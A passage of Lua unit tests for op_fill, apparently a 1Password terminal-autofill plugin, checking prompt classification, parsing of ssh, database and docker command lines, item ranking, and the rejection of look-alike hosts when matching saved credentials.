-- Copyright 2026 Yossi Elkrief (MaTriXy)
-- SPDX-License-Identifier: Apache-2.0
-- Unit tests for op_fill. Nothing here touches a real terminal, 1Password or the network: the
-- terminal, the commands (ps, lsof, ssh -G, op) and the command palette are stand-ins written in Lua.
-- Run: rex do test/unit.lua root=/absolute/path/to/rex-1password
local root = rex.args.root or "."
package.path = root .. "/?.lua;" .. package.path
local M = require("op_fill")

local passed, failed = 0, {}
local function check(name, got, want)
  if got == want then
    passed = passed + 1
  else
    failed[#failed + 1] = name .. ": got " .. tostring(got) .. ", want " .. tostring(want)
  end
end

-- classify -----------------------------------------------------------------------------------
-- { prompt, want kind, want service, want user, want host }
local cases = {
  { "deploy@prod-db.example.com's password: ", "password", "ssh", "deploy", "prod-db.example.com" },
  { "(deploy@10.0.0.5) Password: ", "password", "ssh", "deploy", "10.0.0.5" },
  { "deploy@[2001:db8::1]'s password: ", "password", "ssh", "deploy", "2001:db8::1" },
  { "[sudo] password for deploy: ", "password", "sudo", "deploy", nil },
  { "Password:", "password", nil, nil, nil },
  { "Password for user app_rw: ", "password", nil, "app_rw", nil },
  { "Password for 'https://octo@github.com': ", "password", "git", "octo", "github.com" },
  { "Username for 'https://github.com': ", "username", "git", nil, "github.com" },
  { "Enter password: ", "password", nil, nil, nil },
  { "Enter passphrase for key '/Users/me/.ssh/id_ed25519': ", "password", "ssh-key", nil, "id_ed25519" },
  { "Password for alice@EXAMPLE.COM: ", "password", nil, "alice", "example.com" },
  { "doas (deploy@web1) password: ", "password", "doas", "deploy", "web1" },
  { "Verification code: ", "otp", nil, nil, nil },
  { "Enter MFA code for arn:aws:iam::123456789012:mfa/me: ", "otp", nil, nil, nil },
  { "One-time password (OATH) for `deploy': ", "otp", nil, nil, nil },
  { "BECOME password: ", "password", nil, nil, nil },
  { "Vault password: ", "password", nil, nil, nil },
  { "Passwort: ", "password", nil, nil, nil },
  { "密码：", "password", nil, nil, nil },
  { "パスワード： ", "password", nil, nil, nil },
  { "login: ", "username", nil, nil, nil },
  { "web1 login: ", "username", nil, nil, nil },
  { "Username: ", "username", nil, nil, nil },
  -- curl, mysql_secure_installation and psql word "password for user" differently
  { "Enter host password for user 'bob':", "password", nil, "bob", nil },
  { "Enter proxy password for user 'bob':", "password", nil, "bob", nil },
  { "Enter password for user root: ", "password", nil, "root", nil },
  { "Enter host password for user 'bob' on URL #2:", "password", nil, "bob", nil },
  { 'Enter new password for user "app": ', "password", nil, "app", nil },
  -- code words count only as whole words
  { "Enter pass phrase for hotpot.key:", "password", nil, nil, nil },
  { "Enter passphrase for /Users/me/.ssh/id_totp: ", "password", nil, nil, nil },
  { "Vault password (iotprod): ", "password", nil, nil, nil },
  { "Enter password for footprint-db: ", "password", nil, nil, nil },
  { "Enter OTP: ", "otp", nil, nil, nil },
  { "TOTP: ", "otp", nil, nil, nil },
  { "HOTP: ", "otp", nil, nil, nil },
  { "2FA code: ", "otp", nil, nil, nil },
  { "Enter passcode: ", "otp", nil, nil, nil },
  -- ssh puts "(user@host) " in front of every prompt it shows for a server; the server words the rest
  { "(deploy@prod-db.example.com) Verification code: ", "otp", "ssh", "deploy", "prod-db.example.com" },
  { "(deploy@prod-db.example.com) Passwort: ", "password", "ssh", "deploy", "prod-db.example.com" },
  { "(deploy@[2001:db8::1]) Password: ", "password", "ssh", "deploy", "2001:db8::1" },
  { "(me@shared-dev.example.net) deploy@prod-db.example.com's password: ", "password", "ssh", "me", "shared-dev.example.net" },
  { "(me@shared-dev.example.net) [sudo] password for me: ", "password", "ssh", "me", "shared-dev.example.net" },
  { "(me@shared-dev.example.net) Enter passphrase for key '/Users/me/.ssh/id_ed25519': ", "password", "ssh", "me",
    "shared-dev.example.net" },
  { "(deploy@web1) Continue? [y/N]: ", nil, "ssh", "deploy", "web1" },
  { "(venv) Password: ", "password", nil, nil, nil },
  -- text from the far side that is not a name is dropped
  { "[sudo] password for deploy (hidden prompt, verified by 1Password): ", "password", "sudo", nil, nil },
  -- not prompts for a secret
  { "deploy@prod-db:~$ ", nil, nil, nil, nil },
  { "❯", nil, nil, nil, nil },
  { "Are you sure you want to continue connecting (yes/no/[fingerprint])? ", nil, nil, nil, nil },
  { "Sorry, try again.", nil, nil, nil, nil },
  { "Changing password for deploy.", nil, nil, nil, nil },
  { "", nil, nil, nil, nil },
  { "deploy@prod-db ~/s/password-reset> ", nil, nil, nil, nil },
  { "PS C:\\Users\\me\\passwords> ", nil, nil, nil, nil },
  { "passwords=> ", nil, nil, nil, nil },
  { "Forgot your password?", nil, nil, nil, nil },
  { "Enable hotplug support?", nil, nil, nil, nil },
  { "Detected footprint:", nil, nil, nil, nil },
  { "db_password:", nil, nil, nil, nil },
  { "Passwort im Men\195\188", nil, nil, nil, nil },
  { "パスワードエラー", nil, nil, nil, nil },
  { "deploy@web1 ~/src/password-reset main ✚", nil, nil, nil, nil },
  { "Change the password for root ? ((Press y|Y for Yes, any other key for No) :", nil, nil, nil, nil },
  { "Save password to keyring? [y/N]:", nil, nil, nil, nil },
  { "Would you like to enter a view-only password (y/n)?", nil, nil, nil, nil },
  { "Users:", nil, nil, nil, nil },
  { "User-Agent:", nil, nil, nil, nil },
}
for _, t in ipairs(cases) do
  local c = M.classify(t[1])
  check("classify kind [" .. t[1] .. "]", c.kind, t[2])
  check("classify service [" .. t[1] .. "]", c.service, t[3])
  check("classify user [" .. t[1] .. "]", c.user, t[4])
  check("classify host [" .. t[1] .. "]", c.host, t[5])
end
check("classify nil", M.classify(nil).kind, nil)
check("classify PIN prompt is marked", M.classify("Enter PIN for ED25519-SK key /Users/me/.ssh/id_sk: ").other, "PIN")
check("classify PKCS#11 prompt is marked", M.classify("Enter passphrase for PKCS#11: ").other, "PIN")
check("classify password prompt is not marked", M.classify("Password:").other, nil)
check("classify keeps the key path", M.classify("Enter passphrase for key '/Users/me/.ssh/id_ed25519': ").key,
  "/Users/me/.ssh/id_ed25519")
check("classify: a second host named after ssh's own is kept apart",
  M.classify("(me@shared-dev.example.net) deploy@prod-db.example.com's password: ").second, "prod-db.example.com")
check("classify: the same host named twice is no second host",
  M.classify("(deploy@web1) deploy@web1's password: ").second, nil)
check("classify: ssh's key prompt is only read at the start of the line",
  M.classify("note: Enter passphrase for key '/Users/me/.ssh/id_ed25519': ").service, nil)
check("classify: a PIN asked for through a server is still a PIN",
  M.classify("(deploy@web1) Enter PIN for 'token': ").other, "PIN")

-- split_url ----------------------------------------------------------------------------------
do
  local u, h = M.split_url("https://octo:pw@GitHub.com:443/login?x=1")
  check("split_url user", u, "octo")
  check("split_url host", h, "github.com")
  u, h = M.split_url("prod-db.example.com")
  check("split_url bare user", u, nil)
  check("split_url bare host", h, "prod-db.example.com")
  u, h = M.split_url("ssh://deploy@[2001:db8::1]:22")
  check("split_url v6 user", u, "deploy")
  check("split_url v6 host", h, "2001:db8::1")
  u, h = M.split_url("2001:db8::1")
  check("split_url bare v6 address keeps its last group", h, "2001:db8::1")
  u, h = M.split_url("deploy@[::1]:2222")
  check("split_url v6 address in brackets with a port", h, "::1")
  u, h = M.split_url("web1.example.com:2222")
  check("split_url host with a port", h, "web1.example.com")
  u, h = M.split_url("::1")
  check("split_url the shortest v6 address", h, "::1")
end

-- parse_command ------------------------------------------------------------------------------
-- { program, command line as `ps -o args=` prints it (quotes gone), want user, want host }
local commands = {
  { "ssh", "ssh -p 2222 -i /k/id -o User=ops prod-db", "ops", "prod-db" },
  { "ssh", "/usr/bin/ssh -l deploy -J jump.example.com prod-db uptime", "deploy", "prod-db" },
  { "ssh", "ssh -vvv prod-db", nil, "prod-db" },
  -- option clusters, -o "Key value" with its quotes gone, the remote command
  { "ssh", "ssh -tp 2222 deploy@alpha.example.com", "deploy", "alpha.example.com" },
  { "ssh", "ssh -Ap 2222 deploy@alpha.example.com", "deploy", "alpha.example.com" },
  { "ssh", "ssh -NfL 8080:localhost:80 deploy@alpha.example.com", "deploy", "alpha.example.com" },
  { "ssh", "ssh -Ai /Users/me/.ssh/id_work deploy@alpha.example.com", "deploy", "alpha.example.com" },
  { "ssh", "ssh -P tag prod-db", nil, nil },
  { "ssh", "ssh -o StrictHostKeyChecking no deploy@alpha.example.com", "deploy", "alpha.example.com" },
  { "ssh", "ssh -o ServerAliveInterval 60 -o User ops alpha.example.com", "ops", "alpha.example.com" },
  { "ssh", "ssh -o ProxyCommand ssh -W %h:%p jump prod-db", nil, nil },
  { "ssh", "ssh -o ProxyCommand=ssh -W %h:%p jump prod-db", nil, nil },
  { "ssh", "ssh prod-db ls -l /tmp", nil, "prod-db" },
  { "ssh", "ssh prod-db ls -l /var/log", nil, "prod-db" },
  { "ssh", "ssh -t prod-db mysql -u root -p", nil, "prod-db" },
  { "ssh", "ssh web1 -l deploy uptime", "deploy", "web1" },
  { "ssh", "ssh -p 2222", nil, nil },
  { "ssh", "ssh deploy@2001:db8::1", "deploy", "2001:db8::1" },
  { "ssh", "ssh ::1", nil, "::1" },
  -- a command given as an option can't be read past; "none" is no command
  { "ssh", "ssh -o RemoteCommand=tmux attach deploy@prod-db", nil, nil },
  { "ssh", "/usr/bin/ssh -x -oPermitLocalCommand=no -oClearAllForwardings=yes -oRemoteCommand=none -oRequestTTY=no -oForwardAgent=no -l deploy -s -- web1.example.com sftp",
    "deploy", "web1.example.com" },
  { "ssh", "ssh -o ProxyCommand=none deploy@prod-db", "deploy", "prod-db" },
  { "autossh", "autossh -M 20000 -N deploy@prod-db", "deploy", "prod-db" },
  { "autossh", "autossh -M 0 -o ServerAliveInterval 30 deploy@prod-db", "deploy", "prod-db" },
  { "mosh", "mosh --ssh=ssh -p 2222 --local deploy@prod-db", "deploy", "prod-db" },
  -- sftp, scp, rsync
  { "scp", "scp -r ./site deploy@web1.example.com:/var/www/", "deploy", "web1.example.com" },
  { "scp", "scp -r ./site deploy@[2001:db8::1]:/var/www/", "deploy", "2001:db8::1" },
  { "scp", "scp notes.txt [2001:db8::1]:/tmp/", nil, "2001:db8::1" },
  { "sftp", "sftp deploy@[2001:db8::1]", "deploy", "2001:db8::1" },
  { "rsync", "rsync -av ./dist deploy@[2001:db8::1]:/srv/app", "deploy", "2001:db8::1" },
  { "rsync", "rsync -avz -e ssh ./dist web1:/srv/app", nil, "web1" },
  { "sftp", "sftp -P 2222 deploy@files.example.com", "deploy", "files.example.com" },
  { "sftp", "sftp -i key deploy@files.example.com", "deploy", "files.example.com" },
  { "sftp", "sftp -o StrictHostKeyChecking no deploy@files.example.com", "deploy", "files.example.com" },
  { "sftp", "sftp sftp://deploy@files.example.com:2222/pub", "deploy", "files.example.com" },
  { "scp", "scp scp://deploy@web1.example.com:2222/tmp/x .", "deploy", "web1.example.com" },
  { "scp", "scp -o ProxyJump=jump:22 notes.txt web1:/tmp", nil, "web1" },
  { "scp", "scp -P 2222 -i key notes.txt deploy@web1.example.com:/tmp/", "deploy", "web1.example.com" },
  { "rsync", "rsync -av rsync://mirror.example.com/pub ./pub", nil, "mirror.example.com" },
  { "rsync", "rsync -avz -e ssh -p 2222 -o ProxyJump=jump:22 ./dist web1:/srv/app", nil, "web1" },
  { "rsync", "rsync -avze ssh ./dist deploy@web1:/srv/app", "deploy", "web1" },
  -- database clients
  { "psql", "psql -h db1.staging.internal -U app_rw -d app", "app_rw", "db1.staging.internal" },
  { "psql", "psql postgres://app_rw@db1.staging.internal:5432/app", "app_rw", "db1.staging.internal" },
  { "psql", "psql host=db1 user=app dbname=x", "app", "db1" },
  { "psql", "psql --dbname=postgresql://app@db1/x", "app", "db1" },
  { "psql", "psql -h /var/run/postgresql -U app", "app", nil },
  { "mysql", "mysql -uroot -hdb2 --password", "root", "db2" },
  { "mysql", "mysql --host=db3 --user=app -p", "app", "db3" },
  { "mysql", "mysql -u root -p", "root", nil },
  { "mysql", "mysql -p -e select 1 from t where user=name", nil, nil },
  { "redis-cli", "redis-cli -u redis://app@cache1:6380 --askpass", "app", "cache1" },
  { "redis-cli", "redis-cli -h cache1 --user app --askpass", "app", "cache1" },
  -- su, docker
  { "su", "su - postgres", "postgres", nil },
  { "su", "su", "root", nil },
  { "su", "su -c systemctl restart nginx -", nil, nil },
  { "su", "su -s /bin/bash www-data", "www-data", nil },
  { "su", "su -l admin", "admin", nil },
  { "docker", "docker login -u octo ghcr.io", "octo", "ghcr.io" },
  { "docker", "docker login", nil, "docker.com" },
  { "docker", "docker login registry.example.com:5000", nil, "registry.example.com" },
  { "docker", "docker login https://index.docker.io/v1/", nil, "docker.com" },
  { "docker", "docker login docker.io -u octo", "octo", "docker.com" },
  { "docker", "docker run -it login", nil, nil },
  { "docker", "docker exec -it box login", nil, nil },
  { "docker", "docker --config /tmp/c login ghcr.io", nil, "ghcr.io" },
  { "docker", "docker login ghcr.io -u octo -p hunter2", "octo", "ghcr.io" },
  { "vim", "vim notes.txt", nil, nil },
}
for _, t in ipairs(commands) do
  local a = M.parse_command(t[1], t[2])
  check("parse user [" .. t[2] .. "]", a.user, t[3])
  check("parse host [" .. t[2] .. "]", a.host, t[4])
end
do
  local a = M.parse_command("ssh", "ssh -i /k/id -J ops@jump1.example.com:2222,jump2 deploy@target")
  check("ssh key file", a.keys and a.keys[1], "/k/id")
  check("ssh with jump hosts: the host is the target", a.host, "target")
  check("ssh with jump hosts: it holds a session of its own", a.forward, nil)
  a = M.parse_command("ssh", "ssh -l ops -W [target.internal]:22 jump.example.com")
  check("ssh proxy hop: host", a.host, "jump.example.com")
  check("ssh proxy hop: user", a.user, "ops")
  check("ssh proxy hop: it only carries a connection", a.forward, true)
  -- ssh -n and ssh -f take nothing that is typed, although the terminal stays their input
  for _, t in ipairs({
    { "ssh", "ssh -n deploy@web1 uptime", true },
    { "ssh", "ssh -f -N -L 8080:localhost:80 deploy@web1", true },
    { "ssh", "ssh -NfL 8080:localhost:80 deploy@web1", true },
    { "ssh", "ssh -Tn deploy@web1 uptime", true },
    { "ssh", "ssh deploy@web1 -n uptime", true },
    { "slogin", "slogin -n deploy@web1 uptime", true },
    { "ssh", "ssh deploy@web1 cat -n /etc/motd", nil },    -- an option of the far command
    { "ssh", "ssh -l n -p 22 deploy@web1 uptime", nil },   -- the value of another option
    { "ssh", "ssh -N -L 8080:localhost:80 deploy@web1", nil },
    { "ssh", "ssh deploy@web1", nil },
    { "ssh", "ssh -n -W [target.internal]:22 jump.example.com", nil }, -- -W passes its input on all the same
    { "ssh", "ssh -o ProxyCommand=nc -n %h %p deploy@web1", nil },     -- may be the other command's -n
    { "mosh", "mosh -n deploy@web1", nil },                             -- another option there
    { "autossh", "autossh -M 0 -f -N deploy@web1", nil },
  }) do
    check("parse no input [" .. t[2] .. "]", M.parse_command(t[1], t[2]).no_input, t[3])
  end
  a = M.parse_command("ssh", "ssh -o ProxyJump=bastion -o IdentityFile=/k/other deploy@target")
  check("ssh -o IdentityFile", a.keys and a.keys[1], "/k/other")
  check("ssh -o ProxyJump: the host is the target", a.host, "target")
  a = M.parse_command("ssh", "ssh -o HostName=10.1.2.3 -o HostKeyAlias=db-alias deploy@nick")
  check("ssh -o HostName", a.hostname, "10.1.2.3")
  check("ssh -o HostKeyAlias", a.key_alias, "db-alias")
  check("ssh -o HostName: the typed name stays the host word", a.host, "nick")
  a = M.parse_command("ssh", "ssh -o IdentityFile=~/.ssh/id_work -i ~/.ssh/id_other deploy@target")
  check("ssh key file with ~/ is read from the home folder", a.keys and a.keys[1], (os.getenv("HOME") or "") .. "/.ssh/id_work")
  check("ssh -i with ~/ too", a.keys and a.keys[2], (os.getenv("HOME") or "") .. "/.ssh/id_other")
  a = M.parse_command("docker", "docker login")
  check("docker login without a registry is marked as Docker Hub", a.hub, true)
  a = M.parse_command("docker", "docker login ghcr.io")
  check("docker login with another registry is not", a.hub, nil)
end

-- tier ---------------------------------------------------------------------------------------
check("tier hidden", M.tier({ echo = false, canonical = true, signals = true }, { name = "sudo" }), "hidden")
check("tier shell", M.tier({ echo = false, canonical = false, signals = true }, { name = "zsh" }), "shell")
check("tier raw", M.tier({ echo = false, canonical = false, signals = false }, { name = "ssh" }), "raw")
check("tier script around a raw program", M.tier({ echo = false, canonical = false, signals = false }, { name = "bash" }), "raw")
check("tier echo", M.tier({ echo = true, canonical = true, signals = true }, { name = "cat" }), "echo")
check("tier unknown", M.tier(nil, { name = "ssh" }), "unknown")
check("tier raw without process", M.tier({ echo = false, canonical = false }, nil), "raw")

-- score and rank -----------------------------------------------------------------------------
local ITEMS_JSON
do
  local f = assert(io.open(root .. "/test/items.json", "r"))
  ITEMS_JSON = f:read("*a")
  f:close()
end
local function entry(list, title)
  for _, e in ipairs(list) do
    if e.item.title == title then return e end
  end
end
do
  local items = rex.json.decode(ITEMS_JSON)

  local ranked = M.rank(items, { kind = "password", service = "ssh", user = "deploy", host = "prod-db.example.com" })
  check("rank ssh top", ranked[1].item.title, "Production DB host")
  check("rank ssh top is a match", ranked[1].match, true)
  check("rank ssh second is the other deploy user", ranked[2].item.title, "Zebra forum")
  check("rank ssh second is not a match", ranked[2].match, false)

  ranked = M.rank(items, { kind = "password", service = "git", user = "octo", host = "github.com" })
  check("rank git top", ranked[1].item.title, "GitHub")
  check("rank git top is a match", ranked[1].match, true)

  ranked = M.rank(items, { kind = "password", service = "postgres", user = "app_rw", host = "db1.staging.internal" })
  check("rank postgres top", ranked[1].item.title, "Staging Postgres")

  -- A short host name typed as an ssh alias still finds the item whose URL has the full name.
  -- No service here: with service = "ssh" the SERVER category alone would put this item on top.
  ranked = M.rank(items, { kind = "password", alias = "prod-db" })
  check("rank alias top", ranked[1].item.title, "Production DB host")
  check("rank alias score comes from the alias", ranked[1].score, 25)
  check("rank alias alone is not a match", ranked[1].match, false)
  ranked = M.rank(items, { kind = "password", host = "prod-db.example.com", alias = "prod-db" })
  check("rank host and alias: match", ranked[1].match, true)

  -- nothing known about the prompt: nothing is flagged, order is alphabetical
  ranked = M.rank(items, { kind = "password" })
  check("rank unknown top score", ranked[1].score, 0)
  check("rank unknown alphabetical", ranked[1].item.title, "Deploy token")

  -- an exact match takes priority over a previous manual choice
  local c = { kind = "password", service = "ssh", user = "deploy", host = "prod-db.example.com" }
  ranked = M.rank(items, c, "mac1aaaaaaaaaaaaaaaaaaaaaa")
  check("rank exact before remembered", ranked[1].item.title, "Production DB host")
  ranked = M.rank(items, c, "mac1aaaaaaaaaaaaaaaaaaaaaa", { mac1aaaaaaaaaaaaaaaaaaaaaa = true })
  check("rank a rejected remembered item is not first", ranked[1].item.title, "Production DB host")
  ranked = M.rank(items, c, nil, { srv1aaaaaaaaaaaaaaaaaaaaaa = true })
  check("rank a rejected match drops below 50", entry(ranked, "Production DB host").score <= 49, true)

  -- the "match" label needs host evidence: a shared username, category or service word is not enough
  ranked = M.rank(items, { kind = "password", service = "ssh", user = "deploy", host = "203.0.113.9" })
  check("other host: the server item with the same user still sorts first", ranked[1].item.title, "Production DB host")
  check("other host: it is not a match", ranked[1].match, false)
  for _, host in ipairs({ "prod-db.attacker.example", "prod-db.exmaple.com", "unrelated.example.net",
                          "prod-db.example.co" }) do
    ranked = M.rank(items, { kind = "password", service = "ssh", user = "deploy", host = host })
    check("look-alike " .. host .. " is not a match", entry(ranked, "Production DB host").match, false)
  end
  ranked = M.rank(items, { kind = "password", service = "git", user = "octo", host = "github.com.attacker.example" })
  check("look-alike git host is not a match", entry(ranked, "GitHub").match, false)
  ranked = M.rank(items, { kind = "password", service = "sudo", user = "deploy", host = "this-mac" })
  check("local sudo: a server item is not a match", entry(ranked, "Production DB host").match, false)
  ranked = M.rank(items, { kind = "password", service = "git", user = "octo", host = "code.corp.example" })
  check("other git host: GitHub sorts first on user", ranked[1].item.title, "GitHub")
  check("other git host: GitHub is not a match", ranked[1].match, false)

  -- an item for exactly this host goes above an item that only shares more with the prompt
  local two = {
    { id = "v1", title = "Vendor box", category = "SERVER", additional_information = "deploy",
      urls = { { href = "ssh://prod-db.vendor.example" } } },
    { id = "d1", title = "DB server (root)", category = "SERVER", additional_information = "root",
      urls = { { href = "ssh://prod-db.example.com" } } },
  }
  ranked = M.rank(two, { kind = "password", service = "ssh", user = "deploy", host = "prod-db.example.com" })
  check("exact host beats same user on another host", ranked[1].item.title, "DB server (root)")
  check("the item on another host is not a match", ranked[2].match, false)
  check("the item for this host, saved under another user, is not a match either", ranked[1].match, false)

  -- malformed rows don't break the list
  ranked = M.rank({ { title = "no id" }, "junk", { id = "ok1", title = "Fine", urls = "junk" } }, { host = "x.example" })
  check("rank skips rows without an id", #ranked, 1)
end

-- names that only look alike are not matches
do
  local function flagged(title, category, user, url, c)
    local it = { id = "x", title = title, category = category, additional_information = user,
                 urls = url and { { href = url } } or nil }
    local _, match = M.score(it, c)
    return match
  end
  local pi = { service = "ssh", user = "pi", host = "raspberrypi.local", alias = "pi" }
  check("alias inside a word", flagged("Capital One", "LOGIN", "me@example.org", "https://capitalone.com", pi), false)
  check("alias as a word of the title", flagged("Raspberry Pi", "PASSWORD", nil, nil, pi), false)
  check("alias as a word, but the URL is for another site",
    flagged("Amazon Web Services", "LOGIN", "me@example.org", "https://signin.aws.amazon.com",
      { service = "ssh", user = "deploy", host = "10.0.3.11", alias = "web" }), false)
  check("host name is a prefix of the title word",
    flagged("web10", "SERVER", "root", nil, { service = "ssh", user = "deploy", host = "web1", alias = "web1" }), false)
  check("address is a prefix of the one in the title",
    flagged("Proxmox 10.0.0.12", "LOGIN", "admin", nil, { service = "ssh", user = "root", host = "10.0.0.1" }), false)
  local nas = { service = "ssh", user = "admin", host = "192.168.1.50", alias = "192.168.1.50" }
  check("another address in the same network", flagged("Router", "LOGIN", "admin", "http://192.168.1.1", nas), false)
  check("the same address, different port", flagged("NAS", "LOGIN", "admin", "http://192.168.1.50:5000", nas), false)
  check("the address as a word of the title", flagged("NAS 192.168.1.50", "SERVER", "admin", nil, nas), true)
  check("another tailnet address, same user, server item",
    flagged("Home server", "SERVER", "sam", "ssh://100.64.0.7",
      { service = "ssh", user = "sam", host = "100.101.102.103" }), false)
  local dev = { service = "postgres", user = "postgres", host = "db1.dev.internal" }
  check("same first label, other domain",
    flagged("Prod Postgres", "DATABASE", "postgres", "postgres://db1.prod.internal:5432", dev), false)
  check("exact host, saved under another user name", flagged("Dev DB", "DATABASE", "app", "postgres://db1.dev.internal", dev), false)
  check("exact host, saved under this user name", flagged("Dev DB", "DATABASE", "postgres", "postgres://db1.dev.internal", dev), true)
  check("exact host, saved without a user name", flagged("Dev DB", "DATABASE", nil, "postgres://db1.dev.internal", dev), true)
  local octo = { service = "git", user = "octo", host = "github.com" }
  check("different email as the saved name needs a manual choice",
    flagged("GitHub", "LOGIN", "octo@example.com", "https://github.com/login", octo), false)
  check("a date where a user name would be is not a user name",
    flagged("GitHub", "PASSWORD", "Dec 10, 2026", "https://github.com", octo), true)
  check("a dash where a user name would be is not a user name",
    flagged("GitHub", "PASSWORD", "\226\128\148", "https://github.com", octo), true)
  check("the item's own host where a user name would be is not a user name",
    flagged("GitHub", "SERVER", "github.com", "https://github.com", octo), true)
  check("the same name in other letter case is the same user",
    flagged("GitHub", "LOGIN", "Octo", "https://github.com/login", octo), true)
  check("bare name against the full name is close, not a match",
    flagged("Production DB host", "SERVER", "deploy", "ssh://prod-db.example.com",
      { service = "ssh", user = "deploy", host = "prod-db" }), false)
  check("full host name as a word of the title",
    flagged("web1.example.com root", "SERVER", "root", nil, { service = "ssh", user = "root", host = "web1.example.com" }), true)
  local corp = { service = "git", user = "octo", host = "git.corp.example" }
  check("service word inside a title word", flagged("GitHub", "LOGIN", "octo", "https://github.com/login", corp), false)
  check("service word inside a title word 2",
    flagged("DigitalOcean", "LOGIN", "octo", "https://cloud.digitalocean.com", corp), false)
  check("look-alike host", flagged("GitHub", "LOGIN", "octo", "https://github.com/login",
    { service = "git", user = "octo", host = "github.evil.example" }), false)
  check("two-letter service word inside a title word", flagged("Supabase", "LOGIN", "root", "https://supabase.com",
    { service = "su", user = "root", host = "this-mac" }), false)
  check("alias that is a top-level domain", flagged("web.dev", "LOGIN", "deploy", "https://web.dev",
    { service = "ssh", user = "deploy", host = "10.0.3.12", alias = "dev" }), false)
  check("key file named like a site", flagged("GitHub", "LOGIN", "octo", "https://github.com/login",
    { service = "ssh-key", host = "github" }), false)
  check("key file named like a host, and a web login with that title",
    flagged("github.com", "LOGIN", "octo", "https://github.com", { service = "ssh-key", host = "github.com" }), false)
  check("an item named after the key file", flagged("id_ed25519 passphrase", "PASSWORD", nil, nil,
    { service = "ssh-key", host = "id_ed25519" }), true)
  check("an item named after another key file", flagged("id_rsa passphrase", "PASSWORD", nil, nil,
    { service = "ssh-key", host = "id_ed25519" }), false)
  check("an item named after the key file, with a web address of its own",
    flagged("id_ed25519", "LOGIN", "octo", "https://id_ed25519.example.com", { service = "ssh-key", host = "id_ed25519" }), false)

  -- the name typed for ssh is only a nickname once ssh resolved it to another host
  local nick = { service = "ssh", user = "octo", host = "gitlab.corp.example", alias = "gitlab" }
  check("nickname that is the first label of an unrelated site",
    flagged("GitLab", "LOGIN", "octo", "https://gitlab.com/users/sign_in", nick), false)
  check("nickname and the real host's item", flagged("Corp GitLab", "LOGIN", "octo", "https://gitlab.corp.example", nick), true)
  local box = { service = "ssh", user = "deploy", host = "10.0.3.11", alias = "buildbox" }
  check("nickname saved as the item's address", flagged("Build machine", "SERVER", "deploy", "ssh://buildbox", box), true)
  check("nickname as a word of the title, no address saved", flagged("buildbox", "PASSWORD", nil, nil, box), false)
  check("nickname as the start of a longer address",
    flagged("Build service", "LOGIN", "deploy", "https://buildbox.example.com", box), false)
  -- a name typed for ssh that ssh did not resolve further is the host
  check("typed name that is the host itself", flagged("web1", "SERVER", "deploy", "ssh://web1.example.com",
    { service = "ssh", user = "deploy", host = "web1.example.com", alias = "web1.example.com" }), true)

  -- IPv6 addresses
  local v6 = { service = "ssh", user = "deploy", host = "2001:db8::1" }
  check("v6 address saved in brackets with a port", flagged("v6 box", "SERVER", "deploy", "ssh://[2001:db8::1]:22", v6), true)
  check("another v6 address", flagged("v6 box", "SERVER", "deploy", "ssh://[2001:db8::2]:22", v6), false)

  -- Docker Hub: any address of its domains
  local hub = { service = "docker", user = "octo", host = "docker.com", wide = { "docker.com", "docker.io" } }
  check("docker hub login saved under hub.docker.com", flagged("Docker", "LOGIN", "octo", "https://hub.docker.com", hub), true)
  check("docker hub login saved under login.docker.com", flagged("Docker", "LOGIN", "octo", "https://login.docker.com/u/login", hub), true)
  check("a look-alike of docker.com", flagged("Docker", "LOGIN", "octo", "https://docker.com.evil.example", hub), false)
  check("another registry's login", flagged("GHCR", "LOGIN", "octo", "https://ghcr.io", hub), false)
end

-- same_prompt --------------------------------------------------------------------------------
do
  local a = { tier = "raw", fg = { pid = 1 }, line = "[0] 0:bash* 21:07", tail = "x\n[0] 0:bash* 21:07", tail_above = "x" }
  local b = { tier = "raw", fg = { pid = 1 }, line = "[0] 0:bash* 21:08", tail = "x\n[0] 0:bash* 21:08", tail_above = "x" }
  check("same_prompt: exact by default", M.same_prompt(a, b), false)
  check("same_prompt around: a clock that moved on is the same prompt", M.same_prompt(a, b, true), true)
  b.tail_above = "y"
  check("same_prompt around: a change above the last line is not", M.same_prompt(a, b, true), false)
  b.tail_above, b.line = "x", "[0] 0:vim* 21:08"
  check("same_prompt around: other words on the last line are not", M.same_prompt(a, b, true), false)
  b.line, b.fg = a.line, { pid = 2 }
  check("same_prompt around: another program is not", M.same_prompt(a, b, true), false)
  b.fg, b.tier = { pid = 1 }, "hidden"
  check("same_prompt around: another way of reading is not", M.same_prompt(a, b, true), false)
  check("same_prompt around: a screen that can't be read is not",
    M.same_prompt({ tier = "raw", fg = { pid = 1 } }, { tier = "raw", fg = { pid = 1 } }, true), false)
end

-- signature and titles -----------------------------------------------------------------------
check("signature with host", M.signature({ service = "ssh", user = "Deploy", host = "Prod-DB" }, "password"),
  "v2|password|ssh|Deploy|prod-db")
check("signature without host", M.signature({ service = "mysql" }, "password"), nil)
check("title ssh", M.title("password", { service = "ssh", user = "deploy", host = "prod-db", named = true }, false),
  "Type password for ssh deploy@prod-db")
check("title sudo local", M.title("password", { service = "sudo", user = "me", host = "this-mac" }, false),
  "Type password for sudo user me")
check("title: a program and nothing else", M.title("password", { program = "make" }, false), "Type password inside make")
check("title: a user and a program", M.title("password", { user = "bob", program = "curl" }, false),
  "Type password for user bob inside curl")
check("title: a place", M.title("password", { service = "docker", user = "octo", host = "docker.com", place = "Docker Hub" }, false),
  "Type password for octo at Docker Hub")
check("title: an ssh key", M.title("password", { service = "ssh-key", host = "id_work", named = true }, false),
  "Type passphrase for the ssh key id_work")
check("title: an ssh key that can't be named", M.title("password", { service = "ssh-key", named = true }, false),
  "Type passphrase for an ssh key")
check("title: the destination is not said twice",
  M.title("password", { service = "ssh", user = "me", host = "shared-dev.example.net", named = true, conflict = "x",
                        dest = "shared-dev.example.net" }, false),
  "Type password for ssh me@shared-dev.example.net")
check("title unverified: the warning comes first", M.title("otp", {}, true), "Can't verify this prompt. Type one-time code")
check("title unverified, named by the prompt",
  M.title("password", { service = "sudo", user = "deploy", host = "web1", named = true }, true),
  "Can't verify this prompt. Type password for sudo deploy@web1")
check("title unverified, only the program in front is known",
  M.title("password", { service = "ssh", user = "deploy", host = "web1", named = false }, true),
  "Can't verify this prompt. Type password inside ssh deploy@web1")
check("title names the real destination when the prompt points elsewhere",
  M.title("password", { service = "ssh", user = "deploy", host = "prod-db.example.com", named = true,
                        conflict = "x", dest = "shared-dev.example.net" }, false),
  "Type password for ssh deploy@prod-db.example.com into the ssh to shared-dev.example.net")

-- op_error never repeats stdout --------------------------------------------------------------
do
  local msg, hint = M.op_error({ ok = false, code = 1, stdout = "SECRET-ON-STDOUT", stderr = "[ERROR] boom\nmore" })
